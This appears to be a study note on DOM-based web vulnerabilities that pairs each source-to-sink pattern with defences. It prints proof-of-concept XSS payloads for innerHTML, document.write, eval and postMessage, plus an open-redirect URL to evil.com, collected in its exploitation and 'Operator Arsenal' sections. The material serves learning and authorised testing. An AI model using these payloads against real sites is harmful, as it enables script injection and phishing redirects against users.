# 🌳 DOM-Based Vulnerabilities
> 🏛️ [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]

> [!TLDR]
> **WHEN:** Client-side JavaScript takes attacker-controllable data (a **source**) and passes it to a dangerous function (a **sink**) — all in the browser, the server never sees the payload.
>
> **FLOW:** FIND SOURCE → TRACE TO SINK → CRAFT PAYLOAD FOR THAT SINK → TRIGGER IN VICTIM BROWSER
>
> **PRIMARY CHECKS:** `location.hash`/`search` → `innerHTML`/`eval`/`document.write`
>
> **GOAL:** DOM XSS, open redirect, client-side CSRF, or cookie/DOM data manipulation.

---

## 🎯 OBJECTIVE

DOM-based bugs live entirely in the page's JavaScript. Attacker-controlled input flows from a **source** (URL, `postMessage`, cookies) into a **sink** (a function that writes HTML, runs code, or navigates) without safe handling. Because the payload need never reach the server, server-side filters and WAFs don't see it — you hunt in the JS.

---

# 🔎 01 — SOURCES → SINKS

| Common Sources | Dangerous Sinks |
|---|---|
| `location` / `location.hash` / `.search` | `eval()`, `Function()` |
| `document.URL` / `document.referrer` | `innerHTML`, `outerHTML`, `document.write()` |
| `window.name` | `element.src`, `location` / `location.href` (redirect) |
| `postMessage` event data | `setTimeout`/`setInterval` (string arg), jQuery `$()`, `.html()` |
| `document.cookie` | `localStorage`/`sessionStorage` write |

> [!CHECK]
> In Burp/DevTools, search the JS for the sinks above, then trace *backwards* to see whether a source reaches them unsanitized. Burp's **DOM Invader** automates this.

---

# 💥 02 — EXPLOITATION

## DOM XSS via `innerHTML`
```text
// vulnerable: document.getElementById('out').innerHTML = location.hash.slice(1)
https://site/#<img src=x onerror=alert(document.domain)>
```

## DOM XSS via `document.write` / search param
```text
// document.write('<img src="'+location.search+'">')
https://site/?x="><svg onload=alert(1)>
```

## `eval` / JS-execution sink
```text
// eval(location.hash.slice(1))
https://site/#alert(document.domain)
```

## DOM open redirect
```text
// location = new URLSearchParams(location.search).get('url')
https://site/?url=https://evil.com
//evil.com      (protocol-relative bypass)
```

## `postMessage` XSS
> [!WHEN]
> A listener trusts `event.data` without checking `event.origin`.
```html
<iframe src="https://target" onload="this.contentWindow.postMessage('<img src=x onerror=alert(1)>','*')"></iframe>
```

---

# 🧪 03 — VERIFICATION

> [!SUCCESS]
> The payload executes purely from a crafted URL/`postMessage` with no server round-trip — `alert(document.domain)` fires, or navigation lands on your controlled host. DOM Invader flags the exact source→sink flow.

---

# 🛡️ 04 — DEFENSE

| Control | Why |
|---|---|
| Avoid dangerous sinks | Use `textContent` not `innerHTML`; never `eval` user data |
| Validate origin on `postMessage` | Check `event.origin` against an allowlist |
| Safe navigation | Allowlist redirect targets; reject `//` and `javascript:` |
| Trusted Types / CSP | Browser-enforced sink protection |

---

# ⚡ 05 — QUICK REFERENCE

| Sink | Payload (via `#`/`?`) |
|---|---|
| `innerHTML` | `#<img src=x onerror=alert(1)>` |
| `document.write` | `?x="><svg onload=alert(1)>` |
| `eval` | `#alert(document.domain)` |
| redirect | `?url=//evil.com` |
| `postMessage` | iframe posts `<img src=x onerror=alert(1)>` |

---

# 🧠 06 — MUST REMEMBER

> [!ABSTRACT]
> **It's always source → sink.** The vuln exists only if attacker-controlled data reaches a dangerous function without sanitization — and it all happens client-side, so server defences are blind to it. Learn the sink list cold, use DOM Invader to trace flows, and remember the payload often rides in the URL **fragment (`#`)**, which never even leaves the browser.

---

# 🧰 OPERATOR ARSENAL

### Fragment payloads (never hit the server)
```text
#<img src=x onerror=alert(document.domain)>
#"><svg onload=alert(document.domain)>
#javascript:alert(document.domain)
#';alert(document.domain)//
```
### Hunt sinks fast
```javascript
// paste in DevTools console to flag risky sinks at runtime
['innerHTML','outerHTML','insertAdjacentHTML','eval','setTimeout','setInterval','document.write','location','src'].forEach(s=>console.log(s))
```
```text
# Burp DOM Invader: enable, set canary, browse → it reports source→sink flows
# grep JS for:  location. | document.URL | postMessage | .hash | .search | eval( | innerHTML
```
### postMessage exploit skeleton
```html
<iframe src="https://target" onload="frames[0].postMessage('<img src=x onerror=alert(1)>','*')"></iframe>
```

# ✅ ENGAGEMENT CHECKLIST
> [!CHECK]
> - [ ] Enumerated sources (hash/search/referrer/postMessage/cookie)
> - [ ] Traced each to a dangerous sink (DOM Invader)
> - [ ] Crafted payload for the specific sink; delivered via `#` where possible
> - [ ] For postMessage → checked missing `origin` validation
> - [ ] Confirmed exec with no server round-trip

---
> [!INFO] 🗂️ Navigation
> 🏛️ Home → [[🏛️ HOME]]  ·  [[PortSwigger_WebSecurity/README|Web Security]]
